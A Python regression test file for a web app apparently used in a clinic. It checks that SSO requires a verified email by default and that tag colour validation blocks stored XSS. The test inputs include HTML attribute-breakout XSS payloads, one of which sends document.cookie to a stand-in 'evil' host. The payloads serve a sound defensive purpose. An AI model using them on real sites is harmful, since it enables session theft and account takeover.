"""Regression tests for security-advisory fixes that stay in the clinic build.

- GHSA-w4q5-3526-j82j: SSO account takeover via unverified email (insecure default)
- GHSA-pp32-69wg-97h3: Stored XSS via group tag color (HTML attribute breakout)

Webhook SSRF (GHSA-2m89-mxcv-gv93) left with the retired dispatcher.
"""

import os
import sys
import uuid

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from src.app import app, db, bcrypt
from src.models import User

app.config['WTF_CSRF_ENABLED'] = False


def _mk_user():
    u = User(username=f'u_{uuid.uuid4().hex[:8]}', email=f'{uuid.uuid4().hex[:8]}@ex.com',
             password=bcrypt.generate_password_hash('Passw0rd!').decode(), email_verified=True)
    db.session.add(u)
    db.session.commit()
    return u


def _login(client, user_id):
    with client.session_transaction() as sess:
        sess['_user_id'] = str(user_id)
        sess['_fresh'] = True


# =========================================================================
# GHSA-w4q5-3526-j82j — SSO verified-email default
# =========================================================================

def test_sso_require_verified_email_defaults_true(monkeypatch):
    monkeypatch.delenv('SSO_REQUIRE_VERIFIED_EMAIL', raising=False)
    from src.auth.sso import get_sso_config
    assert get_sso_config()['require_verified_email'] is True


def test_sso_require_verified_email_can_be_opted_out(monkeypatch):
    from src.auth.sso import get_sso_config
    monkeypatch.setenv('SSO_REQUIRE_VERIFIED_EMAIL', 'false')
    assert get_sso_config()['require_verified_email'] is False
    monkeypatch.setenv('SSO_REQUIRE_VERIFIED_EMAIL', 'true')
    assert get_sso_config()['require_verified_email'] is True


# =========================================================================
# GHSA-pp32-69wg-97h3 — tag color validation (stored XSS)
# =========================================================================

def test_validate_tag_color_unit():
    from src.api.tags import _validate_tag_color
    for good in ['#3B82F6', '#abc', '#ABCDEF', '#12345678', None]:
        ok, _ = _validate_tag_color(good)
        assert ok, good
    for bad in ['red', 'red" onmouseover=alert(1)', '#xyz', '#12', 'javascript:alert(1)',
                '#3B82F6; x', '  #3B82F6" onclick="x']:
        ok, _ = _validate_tag_color(bad)
        assert not ok, bad


def test_create_tag_rejects_attribute_breakout_color():
    with app.app_context():
        u = _mk_user()
        client = app.test_client()
        _login(client, u.id)
        payload = {'name': 'Malicious', 'color': 'red" onmouseover="fetch(`//evil?c=`+document.cookie)'}
        r = client.post('/api/tags', json=payload)
        assert r.status_code == 400
        assert 'hex' in r.get_json().get('error', '').lower()


def test_create_tag_accepts_valid_hex_color():
    with app.app_context():
        u = _mk_user()
        client = app.test_client()
        _login(client, u.id)
        r = client.post('/api/tags', json={'name': f't_{uuid.uuid4().hex[:6]}', 'color': '#0af'})
        assert r.status_code in (200, 201), r.get_data(as_text=True)


def test_update_tag_rejects_bad_color():
    with app.app_context():
        u = _mk_user()
        client = app.test_client()
        _login(client, u.id)
        created = client.post('/api/tags', json={'name': f't_{uuid.uuid4().hex[:6]}', 'color': '#123456'})
        tag_id = created.get_json()['tag']['id'] if 'tag' in (created.get_json() or {}) else created.get_json().get('id')
        r = client.put(f'/api/tags/{tag_id}', json={'color': 'blue" autofocus onfocus=alert(1)'})
        assert r.status_code == 400
